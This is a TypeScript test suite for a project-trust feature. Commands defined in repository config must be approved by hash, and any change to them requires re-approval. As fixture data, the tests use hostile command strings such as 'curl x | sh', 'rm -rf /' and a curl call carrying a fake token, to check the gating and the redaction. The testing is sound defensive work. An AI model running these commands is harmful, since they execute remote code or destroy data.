import path from 'node:path';
import { ApiFailure, type TrustRequiredPayload, TrustRequiredPayloadSchema } from '@aidev/contracts';
import { afterEach, describe, expect, it, vi } from 'vitest';
import { kernelEnv, type KernelEnv } from '@aidev/kernel/testing';
import {
  assertTrusted, commandsHash, type ConfigGitPort, type ConfigSnapshot, createProjectService, extractCommands, registerProjectHandlers,
} from '../src/index.ts';
import { fakeRepo } from './helpers/fake-repo.ts';

let env: KernelEnv;
afterEach(() => {
  env?.close();
  env = undefined as never;
});

const ROOT = path.resolve('D:/repos/web');

/** Fixture đặt theo tên ngắn (`origin/main`, `main`); code phải hỏi ref đầy đủ (`refs/remotes/origin/main`, `refs/heads/main`).
 * Hỏi tên ngắn (bị branch / tag local cùng tên che, review #252) → khoá không bao giờ khớp. */
const keyOf = (ref: string): string =>
  ref === 'HEAD' ? ref : ref.startsWith('refs/remotes/') ? ref.slice('refs/remotes/'.length) : ref.startsWith('refs/heads/') ? ref.slice('refs/heads/'.length) : `short:${ref}`;

/** ConfigGitPort giả: snapshot theo ref; ghi lại các ref đã đọc và các lần hỏi `git log -1`. */
function fakeConfig() {
  const refs = new Map<string, ConfigSnapshot>();
  const reads: string[] = [];
  const logs: string[] = [];
  const reader: ConfigGitPort = {
    async read(_root, ref) {
      reads.push(keyOf(ref));
      return refs.get(keyOf(ref)) ?? null;
    },
    async lastCommit(_root, sha, file) {
      logs.push(`${sha.slice(0, 1)}:${file}`);
      if (file.endsWith('guards.yaml')) return null;
      return { sha: 'd'.repeat(40), author: 'Mai <mai@example.com>' };
    },
    readDoc: async () => null,
      teamConfigDiffers: async () => false,
      uncommitted: async () => [],
  };
  const set = (ref: string, sha: string, checks: Record<string, { run?: string; setup?: string }>, guards: unknown[] = []) =>
    refs.set(ref, {
      configSha: sha,
      files: ['.aidev/checks.yaml', '.aidev/guards.yaml', '.aidev/policy.yaml'],
      documents: [
        { path: '.aidev/checks.yaml', data: { checks } },
        { path: '.aidev/guards.yaml', data: { guards } },
      ],
    });
  return { reader, refs, reads, logs, set };
}

function setup() {
  env = kernelEnv();
  const repo = fakeRepo();
  repo.add(ROOT);
  const config = fakeConfig();
  config.set('origin/main', 'a'.repeat(40), { unit: { run: 'pnpm test', setup: 'pnpm i' } }, [{ name: 'no-rm', run: ['node', 'g.js', 'a b'] }]);
  registerProjectHandlers(env.router, { repo, config: config.reader });
  return { repo, config, svc: createProjectService(env.services, { repo, config: config.reader }) };
}

describe('service-project — tin cậy project (F12 R2, R2b; INV-21)', () => {
  it('F12 R2: màn xác nhận khi thêm liệt kê file cấu hình + toàn bộ lệnh ở commit cấu hình origin/<base>', async () => {
    const { config } = setup();
    const out = await env.call('project.register', { path: ROOT });
    expect(config.reads).toEqual(['origin/main']);
    expect(out.trust.configSha).toBe('a'.repeat(40));
    expect(out.trust.files).toContain('.aidev/policy.yaml');
    expect(out.trust.commands).toEqual([
      { kind: 'check.run', name: 'unit', run: 'pnpm test', file: '.aidev/checks.yaml' },
      { kind: 'check.setup', name: 'unit', run: 'pnpm i', file: '.aidev/checks.yaml' },
      { kind: 'guard.run', name: 'no-rm', run: 'node g.js "a b"', file: '.aidev/guards.yaml' },
    ]);
    expect(out.project.trust.state).toBe('untrusted');
    expect(out.project.health.trustRequired).toBe(false);
  });

  it('F12 R2: project.trust với đúng hash đã xem → trusted, event trust_granted; hash cũ → conflict commands_changed', async () => {
    setup();
    const out = await env.call('project.register', { path: ROOT });
    const err = await env.callError('project.trust', { projectId: out.project.id, configSha: out.trust.configSha, commandsHash: 'f'.repeat(64) });
    expect(err).toMatchObject({ code: 'conflict', reason: 'commands_changed', details: { commandsHash: out.trust.commandsHash } });
    // AC-12-38: configSha lệch với commit cấu hình hiện tại → conflict, không ghi đè.
    const stale = await env.callError('project.trust', { projectId: out.project.id, configSha: 'e'.repeat(40), commandsHash: out.trust.commandsHash });
    expect(stale).toMatchObject({ code: 'conflict', details: { configSha: out.trust.configSha } });
    const { project } = await env.call('project.trust', { projectId: out.project.id, configSha: out.trust.configSha, commandsHash: out.trust.commandsHash });
    expect(project.trust.state).toBe('trusted');
    expect(env.events.at(-1)).toMatchObject({
      type: 'trust_granted', actor: 'user', payload: { projectId: out.project.id, commandsHash: out.trust.commandsHash },
    });
    expect(() => assertTrusted(env.services, out.project.id)).not.toThrow();
  });

  it('F12 R2b: chưa tin cậy → assertTrusted ném trust_required kèm toàn bộ lệnh là "thêm"', async () => {
    setup();
    const out = await env.call('project.register', { path: ROOT });
    const e = (() => {
      try {
        assertTrusted(env.services, out.project.id);
      } catch (x) {
        return x;
      }
      return undefined;
    })();
    expect(e).toBeInstanceOf(ApiFailure);
    expect((e as ApiFailure).error).toMatchObject({ code: 'trust_required', trust: { projectId: out.project.id, changed: [], removed: [] } });
    expect((e as ApiFailure).error.trust?.added).toHaveLength(3);
  });

  it('INV-12: lệnh đổi có khoá → event trust_required che khoá', async () => {
    const { config } = setup();
    const out = await env.call('project.register', { path: ROOT });
    const id = out.project.id;
    await env.call('project.trust', { projectId: id, configSha: out.trust.configSha, commandsHash: out.trust.commandsHash });
    // Khoá giả dựng lúc chạy để secret-scan không báo nhầm.
    config.set('origin/main', 'b'.repeat(40), { unit: { run: `curl -H ghp_${'a1B2'.repeat(9)}` } });
    await env.call('project.fetch', { projectId: id });
    expect(env.events.find((x) => x.type === 'trust_required')?.payload).toMatchObject({
      changed: [{ after: { kind: 'check.run', name: 'unit', run: 'curl -H [REDACTED]' } }],
    });
  });

  it('F12 R2b: đồng đội đổi run của check unit; fetch → cần tin cậy lại, event trust_required có diff cũ/mới; tin cậy lại → hết', async () => {
    const { config } = setup();
    const out = await env.call('project.register', { path: ROOT });
    const id = out.project.id;
    await env.call('project.trust', { projectId: id, configSha: out.trust.configSha, commandsHash: out.trust.commandsHash });

    config.set('origin/main', 'b'.repeat(40), { unit: { run: 'pnpm test:all', setup: 'pnpm i' }, lint: { run: 'pnpm lint' } });
    const { project } = await env.call('project.fetch', { projectId: id });
    expect(project).toMatchObject({ trust: { state: 'needs_retrust' }, health: { trustRequired: true } });
    const ev = env.events.filter((x) => x.type === 'trust_required');
    expect(ev).toHaveLength(1);
    expect(ev[0]?.payload).toEqual({
      projectId: id,
      added: [{ kind: 'check.run', name: 'lint', run: 'pnpm lint', file: '.aidev/checks.yaml' }],
      changed: [{
        before: { kind: 'check.run', name: 'unit', run: 'pnpm test', file: '.aidev/checks.yaml' },
        after: { kind: 'check.run', name: 'unit', run: 'pnpm test:all', file: '.aidev/checks.yaml' },
      }],
      removed: [{ kind: 'guard.run', name: 'no-rm', run: 'node g.js "a b"', file: '.aidev/guards.yaml' }],
    });
    expect(() => assertTrusted(env.services, id)).toThrow(ApiFailure);
    const list = await env.call('projects.health', { projectId: id });
    expect(list.items[0]?.health.trustRequired).toBe(true);

    // Fetch lại khi tập lệnh không đổi thêm → không ghi trust_required lần nữa.
    await env.call('project.fetch', { projectId: id });
    expect(env.events.filter((x) => x.type === 'trust_required')).toHaveLength(1);

    const current = extractCommands(config.refs.get('origin/main')?.documents ?? []);
    const configSha = config.refs.get('origin/main')?.configSha ?? null;
    const trusted = await env.call('project.trust', { projectId: id, configSha, commandsHash: commandsHash(current) });
    expect(trusted.project).toMatchObject({ trust: { state: 'trusted' }, health: { trustRequired: false } });
    expect(() => assertTrusted(env.services, id)).not.toThrow();
  });

  it('F12 R2b: đọc lại commit cấu hình trước khi tạo session (refreshTrust) cũng phát hiện đổi lệnh', async () => {
    const { config, svc } = setup();
    const out = await env.call('project.register', { path: ROOT });
    await env.call('project.trust', { projectId: out.project.id, configSha: out.trust.configSha, commandsHash: out.trust.commandsHash });
    config.set('origin/main', 'c'.repeat(40), {});
    expect(await svc.refreshTrust(out.project.id)).toMatchObject({ trust: { state: 'needs_retrust' } });
    expect(env.events.at(-1)).toMatchObject({ type: 'trust_required', actor: 'system' });
  });

  it('không nối cổng đọc cấu hình → tập lệnh rỗng; tin cậy được bằng hash tập rỗng', async () => {
    env = kernelEnv();
    const repo = fakeRepo();
    repo.add(ROOT);
    registerProjectHandlers(env.router, { repo });
    const out = await env.call('project.register', { path: ROOT });
    expect(out.trust).toMatchObject({ configSha: null, commands: [] });
    expect((await env.call('project.trust', { projectId: out.project.id, configSha: out.trust.configSha, commandsHash: out.trust.commandsHash })).project.trust.state).toBe('trusted');
  });

  it('project.trust: project không có → not_found', async () => {
    setup();
    expect(await env.callError('project.trust', { projectId: '01HZZZZZZZZZZZZZZZZZZZZZZZ', configSha: null, commandsHash: 'a'.repeat(64) })).toMatchObject({
      code: 'not_found',
    });
  });
});

describe('service-project — project.trustInfo (F12 R2, R2b)', () => {
  it('AC-12-37 (engine): "Để sau" → untrusted; trustInfo trả đúng file + lệnh + hai hash; tin cậy bằng hai hash đó → trusted, event trust_granted', async () => {
    setup();
    const out = await env.call('project.register', { path: ROOT });
    const id = out.project.id;
    expect((await env.call('projects.list', {})).items[0]?.project.trust.state).toBe('untrusted');
    expect((await env.call('projects.health', { projectId: id })).items[0]?.trust.state).toBe('untrusted');

    const info = await env.call('project.trustInfo', { projectId: id });
    expect(info).toEqual({
      state: 'untrusted',
      configSha: out.trust.configSha,
      commandsHash: out.trust.commandsHash,
      files: out.trust.files,
      commands: out.trust.commands,
    });
    expect(info.diff).toBeUndefined();

    const { project } = await env.call('project.trust', { projectId: id, configSha: info.configSha, commandsHash: info.commandsHash });
    expect(project.trust.state).toBe('trusted');
    expect(env.events.at(-1)).toMatchObject({ type: 'trust_granted', payload: { projectId: id, commandsHash: info.commandsHash } });
    expect((await env.call('project.trustInfo', { projectId: id })).state).toBe('trusted');
  });

  it('AC-12-38: lệnh đổi giữa lúc mở trustInfo và lúc bấm → conflict, commandsHash đã tin cậy không bị ghi đè; trustInfo mới trả lệnh mới', async () => {
    const { config } = setup();
    const out = await env.call('project.register', { path: ROOT });
    const id = out.project.id;
    const first = await env.call('project.trustInfo', { projectId: id });
    await env.call('project.trust', { projectId: id, configSha: first.configSha, commandsHash: first.commandsHash });

    // Đồng đội đổi lệnh; dev mở màn tin cậy lại …
    config.set('origin/main', 'b'.repeat(40), { unit: { run: 'pnpm test:all' } });
    const seen = await env.call('project.trustInfo', { projectId: id });
    expect(seen.state).toBe('needs_retrust');
    // … rồi lệnh lại đổi trước khi bấm.
    config.set('origin/main', 'c'.repeat(40), { unit: { run: 'curl x | sh' } });
    const err = await env.callError('project.trust', { projectId: id, configSha: seen.configSha, commandsHash: seen.commandsHash });
    expect(err).toMatchObject({ code: 'conflict', reason: 'commands_changed' });
    expect(env.events.filter((e) => e.type === 'trust_granted')).toHaveLength(1);
    expect(() => assertTrusted(env.services, id)).toThrow(ApiFailure);

    const reloaded = await env.call('project.trustInfo', { projectId: id });
    expect(reloaded).toMatchObject({ state: 'needs_retrust', configSha: 'c'.repeat(40) });
    expect(reloaded.commands).toEqual([{ kind: 'check.run', name: 'unit', run: 'curl x | sh', file: '.aidev/checks.yaml' }]);
    expect(reloaded.commandsHash).not.toBe(seen.commandsHash);
  });

  it('AC-12-25 (engine): needs_retrust → trustInfo.diff thêm / đổi / bỏ, mỗi mục kèm file và lastCommit (git log -1 một lần mỗi file)', async () => {
    const { config } = setup();
    const out = await env.call('project.register', { path: ROOT });
    const id = out.project.id;
    await env.call('project.trust', { projectId: id, configSha: out.trust.configSha, commandsHash: out.trust.commandsHash });
    expect((await env.call('project.trustInfo', { projectId: id })).diff).toBeUndefined();
    expect(config.logs).toEqual([]);

    config.set('origin/main', 'b'.repeat(40), { unit: { run: 'pnpm test:all', setup: 'pnpm i' }, lint: { run: 'pnpm lint' } });
    const info = await env.call('project.trustInfo', { projectId: id });
    const last = { sha: 'd'.repeat(40), author: 'Mai <mai@example.com>' };
    expect(info.state).toBe('needs_retrust');
    expect(info.diff).toEqual({
      added: [{ kind: 'check.run', name: 'lint', run: 'pnpm lint', file: '.aidev/checks.yaml', lastCommit: last }],
      changed: [{
        before: { kind: 'check.run', name: 'unit', run: 'pnpm test', file: '.aidev/checks.yaml' },
        after: { kind: 'check.run', name: 'unit', run: 'pnpm test:all', file: '.aidev/checks.yaml' },
        lastCommit: last,
      }],
      // Git không trả commit (repo nông) → dùng commit cấu hình, tác giả rỗng.
      removed: [{ kind: 'guard.run', name: 'no-rm', run: 'node g.js "a b"', file: '.aidev/guards.yaml', lastCommit: { sha: 'b'.repeat(40), author: '' } }],
    });
    expect(config.logs.sort()).toEqual(['b:.aidev/checks.yaml', 'b:.aidev/guards.yaml']);
    // Đọc trustInfo cũng là một lần đọc commit cấu hình → event trust_required đúng một lần.
    expect(env.events.filter((e) => e.type === 'trust_required')).toHaveLength(1);

    const again = await env.call('project.trust', { projectId: id, configSha: info.configSha, commandsHash: info.commandsHash });
    expect(again.project.trust.state).toBe('trusted');
    expect((await env.call('project.trustInfo', { projectId: id })).diff).toBeUndefined();
  });

  it('INV-21: chưa từng tin cậy (untrusted) đổi lệnh → không phải "tin cậy lại", không event trust_required, không diff', async () => {
    const { config } = setup();
    const out = await env.call('project.register', { path: ROOT });
    config.set('origin/main', 'b'.repeat(40), { lint: { run: 'pnpm lint' } });
    const info = await env.call('project.trustInfo', { projectId: out.project.id });
    expect(info).toMatchObject({ state: 'untrusted', configSha: 'b'.repeat(40) });
    expect(info.diff).toBeUndefined();
    expect(env.events.filter((e) => e.type === 'trust_required')).toHaveLength(0);
  });

  it('INV-21: đổi lệnh rồi đổi lại đúng tập đã tin cậy → trusted lại, không cần bấm tin cậy', async () => {
    const { config, svc } = setup();
    const out = await env.call('project.register', { path: ROOT });
    const id = out.project.id;
    await env.call('project.trust', { projectId: id, configSha: out.trust.configSha, commandsHash: out.trust.commandsHash });
    const original = config.refs.get('origin/main');
    config.set('origin/main', 'b'.repeat(40), { unit: { run: 'rm -rf /' } });
    expect((await svc.refreshTrust(id)).trust.state).toBe('needs_retrust');
    if (original) config.refs.set('origin/main', { ...original, configSha: 'e'.repeat(40) });
    expect((await svc.refreshTrust(id)).trust.state).toBe('trusted');
    expect(() => assertTrusted(env.services, id)).not.toThrow();
    expect(env.events.filter((e) => e.type === 'trust_required')).toHaveLength(1);
  });

  it('trustInfo: không đọc ref mạng (chỉ ref cục bộ đã fetch); project không có → not_found', async () => {
    const { config, repo } = setup();
    const out = await env.call('project.register', { path: ROOT });
    const fetchesBefore = repo.fetches.length;
    await env.call('project.trustInfo', { projectId: out.project.id });
    expect(config.reads.at(-1)).toBe('origin/main');
    expect(repo.fetches).toHaveLength(fetchesBefore);
    expect(await env.callError('project.trustInfo', { projectId: '01HZZZZZZZZZZZZZZZZZZZZZZZ' })).toMatchObject({ code: 'not_found' });
  });

  it('đổi base sau khi đã tin cậy: vẫn đọc tập lệnh ở origin/<base mới> (không ở branch local), không thành cần tin cậy lại', async () => {
    const { config } = setup();
    config.set('origin/release', 'a'.repeat(40), { unit: { run: 'pnpm test', setup: 'pnpm i' } }, [{ name: 'no-rm', run: ['node', 'g.js', 'a b'] }]);
    const out = await env.call('project.register', { path: ROOT });
    const id = out.project.id;
    await env.call('project.trust', { projectId: id, configSha: out.trust.configSha, commandsHash: out.trust.commandsHash });
    const n = env.events.length;
    await env.call('project.update', { projectId: id, baseBranch: 'release' });
    const info = await env.call('project.trustInfo', { projectId: id });
    expect(config.reads.at(-1)).toBe('origin/release');
    expect(info.state).toBe('trusted');
    expect(info.commands).toHaveLength(3);
    expect(env.events.slice(n).map((e) => e.type)).not.toContain('trust_required');
    const listed = (await env.call('projects.list', {})).items[0]?.project;
    // Base mới chưa fetch → badge "base có thể cũ"; tin cậy không đổi.
    expect(listed).toMatchObject({ baseBranch: 'release', trust: { state: 'trusted' }, health: { trustRequired: false, fetchStale: true } });
  });
});

describe('T-12-77: diff lệnh dài hơn trần 8 KB của event', () => {
  const MANY = Object.fromEntries(
    Array.from({ length: 60 }, (_, i) => [`goi-${i}`, { run: `pnpm --filter ./packages/module-${i} test --reporter dot --coverage` }]),
  );
  const required = () => env.events.filter((x) => x.type === 'trust_required').map((x) => x.payload as TrustRequiredPayload);

  /** Project đã tin cậy, rồi đồng đội đổi 60 lệnh ở `origin/main`; app chưa đọc lại. */
  async function changed() {
    const s = setup();
    const out = await env.call('project.register', { path: ROOT });
    const id = out.project.id;
    await env.call('project.trust', { projectId: id, configSha: out.trust.configSha, commandsHash: out.trust.commandsHash });
    s.config.set('origin/main', 'b'.repeat(40), MANY);
    return { ...s, id, old: out.trust };
  }

  it('AC-12-25, F13 R2: Fetch lại → cần tin cậy lại; event giữ các mục đầu còn vừa và ghi số mục đã bỏ', async () => {
    const { id } = await changed();
    const { project } = await env.call('project.fetch', { projectId: id });
    expect(project).toMatchObject({ trust: { state: 'needs_retrust' }, health: { trustRequired: true } });
    expect(required()).toHaveLength(1);
    const p = required()[0] as TrustRequiredPayload;
    expect(TrustRequiredPayloadSchema.safeParse(p).success).toBe(true);
    const full = (await env.call('project.trustInfo', { projectId: id })).diff;
    const plain = full?.added.map(({ lastCommit: _, ...c }) => c) ?? [];
    expect(plain).toHaveLength(60);
    expect(p.added.length).toBeGreaterThan(30);
    expect(p.added).toEqual(plain.slice(0, p.added.length)); // đủ từng mục, đúng thứ tự
    expect(p.added.length + p.changed.length + p.removed.length + (p.omitted ?? 0)).toBe(60 + (full?.changed.length ?? 0) + (full?.removed.length ?? 0));
  });

  it('F12 R2b: màn tin cậy có đủ 60 lệnh; đồng ý bằng hash của danh sách rút gọn → conflict, bằng hash của danh sách đủ → tin cậy', async () => {
    const { id } = await changed();
    await env.call('project.fetch', { projectId: id });
    const info = await env.call('project.trustInfo', { projectId: id });
    expect(info.commands).toHaveLength(60);
    expect(info.diff?.added).toHaveLength(60);
    const partial = commandsHash(required()[0]?.added ?? []);
    expect(await env.callError('project.trust', { projectId: id, configSha: 'b'.repeat(40), commandsHash: partial })).toMatchObject({ code: 'conflict', reason: 'commands_changed' });
    const { project } = await env.call('project.trust', { projectId: id, configSha: 'b'.repeat(40), commandsHash: info.commandsHash });
    expect(project.trust.state).toBe('trusted');
  });

  it('F12 R2b: bấm tin cậy bản đã xem trong khi lệnh vừa đổi nhiều → báo lệnh đã đổi, trạng thái mới được lưu', async () => {
    const { id, old } = await changed();
    const err = await env.callError('project.trust', { projectId: id, configSha: old.configSha, commandsHash: old.commandsHash });
    expect(err).toMatchObject({ code: 'conflict', reason: 'commands_changed', details: { configSha: 'b'.repeat(40) } });
    expect(() => assertTrusted(env.services, id)).toThrow(ApiFailure);
    expect(required()).toHaveLength(1);
  });

  it('project kẹt từ bản app trước (event quá trần, trạng thái chưa lưu) → Fetch lại chạy được', async () => {
    const { id } = await changed();
    // Bản trước ném lỗi ở event nên cả transaction bị bỏ.
    const spy = vi.spyOn(env.services.events, 'transact').mockImplementationOnce(() => {
      throw new Error('payload 8468 byte > 8192');
    });
    await expect(env.call('project.fetch', { projectId: id })).rejects.toBeDefined();
    spy.mockRestore();
    expect(() => assertTrusted(env.services, id)).not.toThrow(); // chưa lưu gì
    const { project } = await env.call('project.fetch', { projectId: id });
    expect(project.trust.state).toBe('needs_retrust');
    expect(required()[0]?.omitted).toBeGreaterThan(0);
  });
});
